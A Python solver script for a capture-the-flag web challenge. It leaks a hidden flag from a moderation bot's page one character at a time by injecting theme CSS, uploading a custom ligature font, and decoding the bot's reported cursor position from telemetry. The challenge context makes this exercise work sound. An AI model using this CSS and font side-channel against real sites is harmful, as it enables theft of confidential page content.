#!/usr/bin/env python3
"""Cursor Parallax solver.

The editorial moderation page renders the flag as text inside .audit-mark and
loads the creator's theme CSS.  CSS cannot read text, but it can load a custom
font.  We make the rendered width of the flag encode which character follows a
known prefix: each candidate continuation is replaced by a distinct-width
ligature glyph.  The iframe that frames the player sits after the audit block,
so the iframe's x offset (and therefore the relative cursor coordinate the bot
reports through player telemetry) equals a fixed base minus the flag width.
Each review leaks one more character.  No flag is submitted anywhere.
"""
import base64, csv, io, json, os, re, sys, time
import requests, urllib3
urllib3.disable_warnings()
from make_leak_font import build

HERE = os.path.dirname(os.path.abspath(__file__))
APP = os.environ.get("CP_APP") or (sys.argv[1] if len(sys.argv) > 1 else "https://web-cursor-parallax.challenges.bsides.shellmates.club")
INFO = os.environ.get("CP_INFO", os.path.join(HERE, "cursor_account.json"))
CANDS = list("abcdefghijklmnopqrstuvwxyz0123456789_}")  # 38
ALPH = list("abcdefghijklmnopqrstuvwxyz0123456789_}")

info = json.load(open(INFO))
s = requests.Session(); s.verify = False

def req(method, path, **kw):
    last = None
    for attempt in range(10):
        try:
            return s.request(method, APP + path, timeout=20, **kw)
        except Exception as exc:
            last = exc
            try:
                s.close()
            except Exception:
                pass
            time.sleep(0.4 * (attempt + 1))
    raise last

r = req("POST", "/login", data={"username": info["user"], "password": info["pass"]}, allow_redirects=False)
assert r.status_code == 303, (r.status_code, r.text[:200])
VID = info["vid"]
STATE = os.path.join(HERE, "cursor_state.json")

def set_theme():
    theme = f'''@font-face{{font-family:LeakFont;src:url('/assets/{VID}/probe.ttf') format("truetype");font-display:block;}}
.review-audit{{padding-left:260px!important;}}
.audit-inner{{padding-right:0!important;}}
.audit-label,.audit-note{{display:none!important;}}
.audit-mark{{font-family:LeakFont!important;font-size:16px!important;line-height:28px!important;white-space:nowrap!important;}}
'''
    r = req("POST", f"/studio/videos/{VID}/theme", data={"theme": theme}, allow_redirects=False)
    assert r.status_code == 303, r.status_code

def upload_font(path):
    raw = open(path, "rb").read()
    r = req("POST", f"/studio/videos/{VID}/assets",
               files=[("files", ("probe.ttf", raw, "font/ttf"))], allow_redirects=False)
    assert r.status_code == 303, (r.status_code, r.text[:300])

def submit_and_wait():
    before = {j["id"] for j in req("GET", f"/api/studio/videos/{VID}/reviews").json()["jobs"]}
    r = req("POST", f"/studio/videos/{VID}/submit", allow_redirects=False)
    assert r.status_code == 303, (r.status_code, r.text[:200])
    jid = None
    for _ in range(100):
        time.sleep(0.25)
        jobs = req("GET", f"/api/studio/videos/{VID}/reviews").json()["jobs"]
        new = [j for j in jobs if j["id"] not in before]
        if new:
            jid = new[0]["id"]
            if new[0]["status"] in ("done", "failed"):
                assert new[0]["status"] == "done", new[0]
                return jid
    raise RuntimeError("review did not finish")

def moves_for(job):
    txt = req("GET", f"/api/studio/videos/{VID}/events.csv", params={"job": job}).text
    reader = csv.DictReader(io.StringIO(txt))
    out = []
    for row in reader:
        if row["event"] == "move" and row["cursor_x"] != "":
            out.append((int(row["cursor_x"]), int(row["cursor_y"])))
    return out

set_theme()
if os.environ.get("CP_PREFIX"):
    prefix = os.environ["CP_PREFIX"]
elif os.path.exists(STATE):
    prefix = json.load(open(STATE))["prefix"]
else:
    prefix = "shellmates{"
print("[*] start prefix:", prefix, "len", len(prefix))
while not prefix.endswith("}"):
    # regenerate font for this prefix
    build(prefix, CANDS, os.path.join(HERE, "probe.ttf"))
    upload_font(os.path.join(HERE, "probe.ttf"))
    job = submit_and_wait()
    moves = moves_for(job)
    print(f"[*] prefix len {len(prefix)} job {job} moves={moves}")
    # Final click is at (900,466) -> relative (x, 142).  Pick the move closest
    # to that click y, then decode x = 544 - 12*i.
    if not moves:
        raise RuntimeError("no move event for job " + job)
    moves_sorted = sorted(moves, key=lambda xy: abs(xy[1] - 142))
    x, y = moves_sorted[0]
    idx = round((544 - x) / 12)
    if not (0 <= idx < len(CANDS)):
        raise RuntimeError(f"decoded index out of range: x={x} idx={idx} moves={moves}")
    ch = CANDS[idx]
    print(f"    x={x} y={y} -> index {idx} -> {ch!r}  residual={(544 - x) - 12*idx:+.2f}")
    prefix += ch
    json.dump({"prefix": prefix}, open(STATE, "w"))
    print("[*] flag so far:", prefix)
    if prefix.endswith("}"):
        break
    time.sleep(0.1)

print("[+] FLAG:", prefix)
open(os.path.join(HERE, "cursor_flag.txt"), "w").write(prefix + "\n")
